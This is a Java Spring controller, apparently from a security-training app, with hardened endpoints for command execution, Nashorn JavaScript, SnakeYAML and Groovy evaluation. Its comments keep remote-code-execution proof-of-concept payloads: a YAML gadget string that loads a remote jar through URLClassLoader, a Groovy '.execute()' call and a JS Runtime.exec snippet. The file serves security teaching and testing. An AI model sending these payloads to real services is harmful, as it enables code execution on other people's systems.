package org.joychou.controller;

import groovy.lang.GroovyShell;
import lombok.extern.slf4j.Slf4j;
import org.codehaus.groovy.ast.expr.BinaryExpression;
import org.codehaus.groovy.ast.expr.BooleanExpression;
import org.codehaus.groovy.ast.expr.ConstantExpression;
import org.codehaus.groovy.ast.expr.Expression;
import org.codehaus.groovy.ast.expr.TernaryExpression;
import org.codehaus.groovy.ast.expr.UnaryMinusExpression;
import org.codehaus.groovy.ast.expr.UnaryPlusExpression;
import org.codehaus.groovy.ast.stmt.BlockStatement;
import org.codehaus.groovy.ast.stmt.ExpressionStatement;
import org.codehaus.groovy.ast.stmt.ReturnStatement;
import org.codehaus.groovy.ast.stmt.Statement;
import org.codehaus.groovy.control.CompilerConfiguration;
import org.codehaus.groovy.control.customizers.SecureASTCustomizer;
import org.codehaus.groovy.syntax.Types;
import org.joychou.security.SecurityUtil;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;
import org.springframework.web.util.HtmlUtils;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;

import javax.script.Bindings;
import javax.script.ScriptContext;
import javax.script.ScriptEngine;
import java.io.BufferedInputStream;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;
import java.util.Arrays;
import java.util.Collections;
import java.util.regex.Pattern;


/**
 * Java code execute
 *
 * @author JoyChou @ 2018-05-24
 */
@Slf4j
@RestController
@RequestMapping("/rce")
public class Rce {

    private static final Pattern SAFE_JS_URL = Pattern.compile("^https?://[A-Za-z0-9._~:/?#@!$&'()*+,;=%-]+$");

    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        StringBuilder sb = new StringBuilder();

        // No shell: allowlisted executable + validated argv only.
        String[] argv = SecurityUtil.cmdArgv(cmd);
        if (null == argv) {
            return "Bad boy. I got u.";
        }

        try {
            Process p = new ProcessBuilder(argv).start();
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }

            if (p.waitFor() != 0) {
                if (p.exitValue() == 1)
                    return "Command exec failed!!";
            }

            inBr.close();
            in.close();
        } catch (Exception e) {
            return HtmlUtils.htmlEscape(e.toString());
        }
        return HtmlUtils.htmlEscape(sb.toString());
    }


    /**
     * <a href="http://localhost:8080/rce/ProcessBuilder?cmd=whoami">POC</a>
     */
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        // No shell: allowlisted executable + validated argv only.
        String[] arrCmd = SecurityUtil.cmdArgv(cmd);
        if (null == arrCmd) {
            return "Bad boy. I got u.";
        }

        try {
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }
        } catch (Exception e) {
            return HtmlUtils.htmlEscape(e.toString());
        }

        return HtmlUtils.htmlEscape(sb.toString());
    }


    /**
     * http://localhost:8080/rce/jscmd?jsurl=http://xx.yy/zz.js
     *
     * curl http://xx.yy/zz.js
     * var a = mainOutput(); function mainOutput() { var x=java.lang.Runtime.getRuntime().exec("open -a Calculator");}
     *
     * @param jsurl js url
     */
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        // Only load scripts from allowlisted domains; reject anything that could break out of the JS string.
        String safeUrl = SecurityUtil.checkURL(jsurl);
        if (null == safeUrl || !SAFE_JS_URL.matcher(safeUrl).matches()) {
            throw new IllegalArgumentException("Illegal jsurl");
        }
        // Deny the script access to every Java class (no java.lang.Runtime etc).
        ScriptEngine engine = newSandboxedNashornEngine();
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", safeUrl);
        engine.eval(cmd, bindings);
    }

    /**
     * Creates a Nashorn engine whose ClassFilter denies every Java class. Nashorn is looked up
     * reflectively so this class still compiles on JDKs without jdk.nashorn.* (removed in JDK 15).
     * Fails closed: if the sandboxed engine cannot be created, no script is evaluated.
     */
    private static ScriptEngine newSandboxedNashornEngine() {
        try {
            Class<?> factoryClass = Class.forName("jdk.nashorn.api.scripting.NashornScriptEngineFactory");
            Class<?> filterClass = Class.forName("jdk.nashorn.api.scripting.ClassFilter");
            Object denyAll = Proxy.newProxyInstance(filterClass.getClassLoader(), new Class<?>[]{filterClass},
                    (proxy, method, args) -> {
                        switch (method.getName()) {
                            case "exposeToScripts":
                                return Boolean.FALSE;
                            case "hashCode":
                                return System.identityHashCode(proxy);
                            case "equals":
                                return proxy == args[0];
                            default:
                                return "DenyAllClassFilter";
                        }
                    });
            Object factory = factoryClass.getDeclaredConstructor().newInstance();
            Method getScriptEngine = factoryClass.getMethod("getScriptEngine", filterClass);
            return (ScriptEngine) getScriptEngine.invoke(factory, denyAll);
        } catch (ReflectiveOperationException | LinkageError e) {
            throw new IllegalStateException("Sandboxed script engine unavailable", e);
        }
    }


    /**
     * http://localhost:8080/rce/vuln/yarm?content=!!javax.script.ScriptEngineManager%20[!!java.net.URLClassLoader%20[[!!java.net.URL%20[%22http://test.joychou.org:8086/yaml-payload.jar%22]]]]
     * yaml-payload.jar: https://github.com/artsploit/yaml-payload
     *
     * @param content payloads
     */
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        // SafeConstructor: only standard YAML types, no arbitrary class instantiation.
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    @GetMapping("/sec/yarm")
    public void secYarm(String content) {
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    /**
     * http://localhost:8080/rce/groovy?content="open -a Calculator".execute()
     * @param content groovy shell
     */
    @GetMapping("groovy")
    public void groovyshell(String content) {
        // Restrict scripts to plain arithmetic: no method calls, imports, closures or property access.
        SecureASTCustomizer secure = new SecureASTCustomizer();
        secure.setClosuresAllowed(false);
        secure.setMethodDefinitionAllowed(false);
        secure.setPackageAllowed(false);
        secure.setIndirectImportCheckEnabled(true);
        // Whitelist setter names of the Groovy 2.4.x API (Spring Boot 1.5.x managed version).
        secure.setImportsWhitelist(Collections.<String>emptyList());
        secure.setStarImportsWhitelist(Collections.<String>emptyList());
        secure.setStaticImportsWhitelist(Collections.<String>emptyList());
        secure.setStaticStarImportsWhitelist(Collections.<String>emptyList());
        secure.setStatementsWhitelist(Arrays.<Class<? extends Statement>>asList(
                BlockStatement.class, ExpressionStatement.class, ReturnStatement.class));
        secure.setExpressionsWhitelist(Arrays.<Class<? extends Expression>>asList(
                ConstantExpression.class, BinaryExpression.class, UnaryMinusExpression.class,
                UnaryPlusExpression.class, BooleanExpression.class, TernaryExpression.class));
        secure.setTokensWhitelist(Arrays.asList(
                Types.PLUS, Types.MINUS, Types.MULTIPLY, Types.DIVIDE, Types.MOD,
                Types.COMPARE_EQUAL, Types.COMPARE_NOT_EQUAL, Types.COMPARE_LESS_THAN,
                Types.COMPARE_LESS_THAN_EQUAL, Types.COMPARE_GREATER_THAN,
                Types.COMPARE_GREATER_THAN_EQUAL));
        CompilerConfiguration config = new CompilerConfiguration();
        config.addCompilationCustomizers(secure);
        GroovyShell groovyShell = new GroovyShell(config);
        groovyShell.evaluate(content);
    }



    public static void main(String[] args) throws Exception{
        Runtime.getRuntime().exec("touch /tmp/x");
    }
}

